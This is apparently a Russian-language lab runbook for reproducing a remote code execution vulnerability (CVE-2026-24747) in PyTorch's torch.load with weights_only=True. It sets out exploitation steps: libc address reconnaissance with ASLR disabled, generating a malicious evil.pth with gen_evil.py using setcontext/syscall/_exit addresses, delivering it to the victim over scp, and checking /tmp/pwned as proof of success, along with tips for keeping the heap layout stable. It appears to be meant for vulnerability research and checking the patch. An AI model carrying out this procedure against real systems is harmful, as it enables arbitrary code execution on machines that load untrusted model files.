# CVE-2026-24747 — воспроизведение RCE (torch.load weights_only=True)

## Условия

| Параметр | Значение |
|---|---|
| Целевая ВМ | 192.168.100.20, пользователь target-user, каталог /opt/lab_v291 |
| torch жертвы | 2.9.1+cpu (уязвимы все < 2.10.0) |
| Python жертвы | 3.12 (venv: /opt/lab_v291/.venv) |
| ASLR | выключен (`setarch -R`) — обязательное условие стабильности адресов |
| PYTHONHASHSEED=0 | фиксирование hash-seed — обязательное условие стабильности раскладки кучи |
| Файлы | gen_evil.py (у атакующего), recon.py + victim.py (на таргете) |

## Шаг 0 — разведка адресов libc (однократно)

    # на таргете:
    cd /opt/lab_v291
    PYTHONHASHSEED=0 setarch -R .venv/bin/python recon.py
    # -> например:
    #    setcontext 0x7ffff7ca7f20
    #    syscall    0x7ffff7d6b720
    #    _exit      0x7ffff7d36110

## Шаг 1 — калибровка (mark-файл: безопасен, OOB-записей нет)

    # атакующий:
    python gen_evil.py --mode mark --out evil.pth
    scp evil.pth target-user@192.168.100.20:/opt/lab_v291/

    # таргет (трижды сверить — числа обязаны совпасть 3/3):
    PYTHONHASHSEED=0 setarch -R .venv/bin/python victim.py; echo exit=$?
    #  [*] dp=0x... impl=0x... SLOT=N ...
    #  [+] survived del
    #  exit=0

## Шаг 2 — бой (fight-файл: тот же terminal mode, что в калибровке)

    # атакующий (подставить dp и SLOT из шага 1, адреса — из шага 0):
    python gen_evil.py --mode fight --dp 0x<dp> --slot <SLOT> \
        --setctx 0x7ffff7ca7f20 --syscall 0x7ffff7d6b720 --exit 0x7ffff7d36110 \
        --out evil.pth
    scp evil.pth target-user@192.168.100.20:/opt/lab_v291/

    # таргет, тем же терминалом, той же командой:
    rm -f /tmp/pwned
    PYTHONHASHSEED=0 setarch -R .venv/bin/python victim.py; echo exit=$?

## Критерий успеха (RCE)

    ls -l /tmp/pwned
    # -rw-rw-r-- 1 target-user target-user 0 ... /tmp/pwned
    # ^ файл создан в контексте процесса жертвы НИЧЕМ кроме torch.load(..., weights_only=True)

    # (корректный exit при успехе: 2 (_exit после open), 128, или SIGSEGV после
    #  выхода из vcall — при условии, что /tmp/pwned уже существует)

## Проверка на пропатченном torch (>= 2.10)

    # тот же evil.pth отклоняется на входе:
    #   UnpicklingError: Can only SETITEM for dict, collections.OrderedDict,
    #   collections.Counter, but got <class 'torch.Tensor'>           (вектор 2)
    #   RuntimeError: record size (...) does not match expected size(...)  (вектор 1)

## Грабли (эмпирика, не наступать)

1. **Режим запуска неизменен** между калибровкой и боем — раскладка кучи
   зависит от tty/pipe (буферизация stdout в pipe к тому же прячет печати).
2. **victim.py не менять/не перезаливать** между шагами 1 и 2 — меняет раскладку.
3. **Никаких лишних scp между шагами** — любой новый файл на target в /opt/lab_v291
   может изменить содержимое каталога и (через readdir/env) раскладку.
4. `_exit`-адрес: `0x7ffff7d36110` — именно 5 hex-цифр в конце (была опечатка `361110`).
